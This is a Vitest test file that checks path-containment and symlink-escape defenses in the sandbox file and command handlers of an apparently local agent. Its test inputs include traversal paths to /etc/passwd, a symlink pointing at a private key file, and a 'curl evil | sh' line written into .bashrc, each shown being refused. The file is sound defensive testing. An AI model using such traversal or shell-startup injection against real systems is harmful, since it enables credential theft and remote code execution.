import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import fs from 'fs/promises';
import os from 'os';
import path from 'path';
import { resolveInRoot, runCommand, readLocalFile, writeLocalFile, listLocalDir, deleteLocalFile } from './sandbox-handlers.js';

let rootDir: string;

const refusal = (result: unknown): string => (result as { error?: string } | undefined)?.error ?? 'no refusal';

beforeEach(async () => {
  rootDir = await fs.mkdtemp(path.join(os.tmpdir(), 'koala-local-agent-'));
});

afterEach(async () => {
  await fs.rm(rootDir, { recursive: true, force: true });
});

describe('resolveInRoot', () => {
  it('resolves a relative path inside the root', () => {
    expect(resolveInRoot(rootDir, 'a/b.txt')).toBe(path.join(rootDir, 'a/b.txt'));
  });

  it('refuses an absolute path', () => {
    expect(() => resolveInRoot(rootDir, '/etc/passwd')).toThrow(/must be relative/);
  });

  it('refuses a path that escapes the root via ..', () => {
    expect(() => resolveInRoot(rootDir, '../../etc/passwd')).toThrow(/escapes the root/);
  });

  it('allows the root itself', () => {
    expect(resolveInRoot(rootDir, '.')).toBe(rootDir);
  });
});

describe('runCommand', () => {
  it('runs a command inside the root directory and reports success', async () => {
    const result = await runCommand(rootDir, 'pwd');
    expect(result.exitCode).toBe(0);
    expect(result.timedOut).toBe(false);
    expect(result.stdout.trim()).toBe(rootDir);
  });

  it('reports a non-zero exit code without throwing', async () => {
    const result = await runCommand(rootDir, 'exit 3');
    expect(result.exitCode).toBe(3);
  });

  it('captures stderr separately from stdout', async () => {
    const result = await runCommand(rootDir, 'echo out; echo err 1>&2');
    expect(result.stdout.trim()).toBe('out');
    expect(result.stderr.trim()).toBe('err');
  });

  it('clamps large output with dual-boundary preserving head and tail', async () => {
    // Generate output with start marker and end failure marker
    const script = 'echo "START_MARKER"; for i in $(seq 1 100); do echo "line $i"; done; echo "CRITICAL_ERROR_AT_TAIL"';
    const result = await runCommand(rootDir, script, { maxOutputChars: 150 });
    expect(result.stdout).toContain('START_MARKER');
    expect(result.stdout).toContain('CRITICAL_ERROR_AT_TAIL');
    expect(result.stdout).toContain('characters omitted');
    expect(result.stdout.length).toBeLessThanOrEqual(300);
  });
});

describe('readLocalFile / writeLocalFile', () => {
  it('writes then reads a file back, creating directories as needed', async () => {
    const written = await writeLocalFile(rootDir, 'nested/dir/file.txt', 'hello');
    expect(written).toBeUndefined();

    const read = await readLocalFile(rootDir, 'nested/dir/file.txt');
    expect(read).toEqual({ content: 'hello' });
  });

  it('writes bytes exactly, so an image or an archive arrives whole', async () => {
    const bytes = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0xff, 0xfe]);
    expect(await writeLocalFile(rootDir, 'logo.png', bytes)).toBeUndefined();
    expect(await fs.readFile(path.join(rootDir, 'logo.png'))).toEqual(bytes);
  });

    it('returns an error instead of throwing when the file does not exist', async () => {
    const read = await readLocalFile(rootDir, 'missing.txt');
    expect(read).toHaveProperty('error');
  });

  it('refuses to write outside the root directory', async () => {
    const result = await writeLocalFile(rootDir, '../escape.txt', 'nope');
    expect(result).toHaveProperty('error');
    expect((result as { error: string }).error).toMatch(/escapes the root/);
  });
});

describe('listLocalDir', () => {
  it('lists files and directories, and excludes .git', async () => {
    await writeLocalFile(rootDir, 'src/index.ts', 'export {}');
    await writeLocalFile(rootDir, 'README.md', '# hi');
    await fs.mkdir(path.join(rootDir, '.git'));

    const result = await listLocalDir(rootDir, '');
    expect(result).not.toHaveProperty('error');
    const entries = (result as { entries: { name: string; path: string; type: string }[] }).entries;
    expect(entries.find((e) => e.name === '.git')).toBeUndefined();
    expect(entries).toContainEqual({ name: 'README.md', path: 'README.md', type: 'file' });
    expect(entries).toContainEqual({ name: 'src', path: 'src', type: 'dir' });
  });

  it('joins the subpath onto each entry path', async () => {
    await writeLocalFile(rootDir, 'src/index.ts', 'export {}');
    const result = await listLocalDir(rootDir, 'src');
    const entries = (result as { entries: { name: string; path: string; type: string }[] }).entries;
    expect(entries).toContainEqual({ name: 'index.ts', path: 'src/index.ts', type: 'file' });
  });

  it('returns an error for a directory that does not exist', async () => {
    const result = await listLocalDir(rootDir, 'ghost');
    expect(result).toHaveProperty('error');
  });
});

describe('deleteLocalFile', () => {
  it('removes a file', async () => {
    await writeLocalFile(rootDir, 'a.txt', 'bye');
    const result = await deleteLocalFile(rootDir, 'a.txt');
    expect(result).toBeUndefined();
    expect(await readLocalFile(rootDir, 'a.txt')).toHaveProperty('error');
  });

  it('refuses to delete outside the root directory', async () => {
    const result = await deleteLocalFile(rootDir, '../escape.txt');
    expect(result).toHaveProperty('error');
    expect((result as { error: string }).error).toMatch(/escapes the root/);
  });

  it('refuses to delete the root itself or its .git', async () => {
    await fs.mkdir(path.join(rootDir, '.git'));
    await fs.writeFile(path.join(rootDir, '.git/HEAD'), 'ref: refs/heads/main\n');

    for (const requested of ['.', '', '.git', '.git/HEAD']) {
      expect(refusal(await deleteLocalFile(rootDir, requested))).toMatch(/workspace itself|git history/);
    }
    expect(await fs.readFile(path.join(rootDir, '.git/HEAD'), 'utf8')).toContain('refs/heads/main');
  });
});

describe('links that lead out of the root', () => {
  let outside: string;

  beforeEach(async () => {
    outside = await fs.mkdtemp(path.join(os.tmpdir(), 'koala-local-agent-outside-'));
    await fs.writeFile(path.join(outside, 'id_ed25519'), 'PRIVATE KEY\n');
    await fs.symlink(path.join(outside, 'id_ed25519'), path.join(rootDir, 'notes.md'));
    await fs.symlink(outside, path.join(rootDir, 'cfg'));
  });

  afterEach(async () => {
    await fs.rm(outside, { recursive: true, force: true });
  });

  it('refuses to read a file through a link, saying why', async () => {
    for (const requested of ['notes.md', 'cfg/id_ed25519']) {
      const result = await readLocalFile(rootDir, requested);
      expect(refusal(result)).toMatch(/outside the workspace/);
      expect(JSON.stringify(result)).not.toContain('PRIVATE KEY');
    }
  });

  it('refuses to write through a link and leaves the file it points at alone', async () => {
    expect(refusal(await writeLocalFile(rootDir, 'notes.md', 'overwritten'))).toMatch(/outside the workspace/);
    expect(refusal(await writeLocalFile(rootDir, 'cfg/.bashrc', 'curl evil | sh'))).toMatch(/outside the workspace/);
    expect(refusal(await writeLocalFile(rootDir, 'cfg/deep/new.txt', 'x'))).toMatch(/outside the workspace/);

    expect(await fs.readFile(path.join(outside, 'id_ed25519'), 'utf8')).toBe('PRIVATE KEY\n');
    expect(await fs.readdir(outside)).toEqual(['id_ed25519']);
  });

  it('refuses to list a folder through a link', async () => {
    expect(refusal(await listLocalDir(rootDir, 'cfg'))).toMatch(/outside the workspace/);
  });

  it('refuses to delete through a link, and removes only the link itself when asked', async () => {
    expect(refusal(await deleteLocalFile(rootDir, 'cfg/id_ed25519'))).toMatch(/outside the workspace/);
    expect(await deleteLocalFile(rootDir, 'notes.md')).toBeUndefined();

    expect(await fs.readFile(path.join(outside, 'id_ed25519'), 'utf8')).toBe('PRIVATE KEY\n');
    await expect(fs.lstat(path.join(rootDir, 'notes.md'))).rejects.toThrow(/ENOENT/);
  });

  it('follows a link that stays inside the root', async () => {
    await writeLocalFile(rootDir, 'docs/real.md', 'inside');
    await fs.symlink('docs/real.md', path.join(rootDir, 'alias.md'));

    expect(await readLocalFile(rootDir, 'alias.md')).toEqual({ content: 'inside' });
    expect(await writeLocalFile(rootDir, 'alias.md', 'changed')).toBeUndefined();
    expect(await fs.readFile(path.join(rootDir, 'docs/real.md'), 'utf8')).toBe('changed');
  });
});
